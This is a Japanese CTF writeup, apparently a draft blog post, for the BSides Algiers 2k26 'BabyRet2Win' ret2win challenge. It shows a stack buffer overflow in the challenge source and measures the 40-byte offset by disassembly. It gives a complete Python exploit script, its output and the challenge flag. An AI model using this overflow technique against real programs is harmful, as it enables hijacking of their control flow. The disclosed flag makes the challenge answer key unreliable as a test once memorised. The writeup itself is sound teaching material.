---
title: "戻り先を書き換えて win を呼ぶ｜BSides Algiers 2k26 BabyRet2Win writeup"
slug: bsides-2k26-baby-ret2-win
date: 2026-12-19
kind: writeup
field: security
summary: "32 バイトの配列に 256 バイト読み込む、スタックのあふれの入門問題。逆アセンブルで戻り先までの距離（40 バイト）を確かめ、戻り先をどこからも呼ばれない win() の番地に書き換えるまでの記録。"
comment: "距離をちゃんと測って、戻り先を書き換えるだけ。基本だけど、ここを手で確かめる癖はずっと大事にしたい。"
draft: true
status: "⏳ 2027/02/03 公開予定"
queue: 52
---

BSides Algiers 2k26 CTF の warmup / pwn の問題「BabyRet2Win」の writeup。スタックのあふれで戻り先を書き換え、用意された関数に飛ぶ（ret2win）の基本形。

> フラグを取得する関数があるのですが、誰も呼び出していません。

- 接続先: `nc warmup-baby-ret2win.challenges.bsides.shellmates.club 12004`
- 配布物: `chall`（x86-64 ELF）・`main.c`・`Dockerfile`
- フラグ: `shellmates{r3turn_t0_s3nd3r_r3turn_t0_w1n}`

## 最初に見たもの

```c
static void win(void) {            // flag.txt を読んで出す。どこからも呼ばれない
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

static void vuln(void) {
    char name[32];
    printf("Name: ");
    read(0, name, 0x100);          // 32 バイトの配列に 256 バイト読む
    puts("Bye.");
}
```

`Dockerfile` のビルド行は `gcc -fno-stack-protector -no-pie main.c -o chall`。

- `-fno-stack-protector`: カナリア（スタックのあふれを検知する値）なし
- `-no-pie`: 実行ファイルの番地が毎回同じ

`checksec` が無くても、ビルド行を読めば守りの有無は分かる。

## 穴

`name[32]` に `read(0, name, 0x100)`。スタック上で `name` の先にある「保存された rbp」と「戻り先の番地」まで書ける。

## 攻め方

1. `win` の番地を調べる。

   ```
   $ nm chall | grep win
   00000000004011f6 t win
   ```

2. `name` から戻り先までの距離を逆アセンブルで確かめる。

   ```
   $ objdump -d --disassemble-symbols=vuln chall
     401287: leaq  -0x20(%rbp), %rax     ← name は rbp-0x20
     40128b: movl  $0x100, %edx
     ...
     401298: callq read
   ```

   `name` は `rbp-0x20`。その上に保存された rbp（8 バイト）、その上が戻り先。距離は 0x20 + 8 = **40 バイト**。

   ソースの「32」だけで決めないこと。コンパイラが配列の前後に詰め物を入れることがあるので、実際の配置は逆アセンブルで見る。

3. 詰め物 40 バイト + `win` の番地（8 バイト、little endian）を送る。

   ```python
   payload = b"A" * 40 + struct.pack("<Q", 0x4011F6)
   ```

4. `vuln` が `ret` すると `win` に飛び、フラグが出る。

## スクリプト

pwntools を使わず、標準ライブラリだけで書いた。

```python
import socket, struct, sys, time
host, port = sys.argv[1], int(sys.argv[2])
payload = b"A" * 40 + struct.pack("<Q", 0x4011F6)
s = socket.create_connection((host, port), timeout=15)
buf = b""
while b"Name: " not in buf:
    buf += s.recv(4096)
s.sendall(payload)
time.sleep(0.5)
s.settimeout(5)
try:
    while True:
        d = s.recv(4096)
        if not d: break
        buf += d
except socket.timeout:
    pass
sys.stdout.write(buf.decode(errors="replace"))
```

```
Name: Bye.
shellmates{r3turn_t0_s3nd3r_r3turn_t0_w1n}
```

## 学び

- 「戻り先を書き換えて、用意された関数に飛ぶ」（ret2win）の基本形。
- `win` の中で `system()` や `printf` を呼ぶ型だと、スタックの 16 バイト境界がずれて落ちることがある。そのときは `win` の前に `ret` だけの小片を 1 つ挟むか、`win` の `push rbp` の次の番地に飛ぶ。今回の `win` は `open/read/write` しか呼ばないので不要だった。
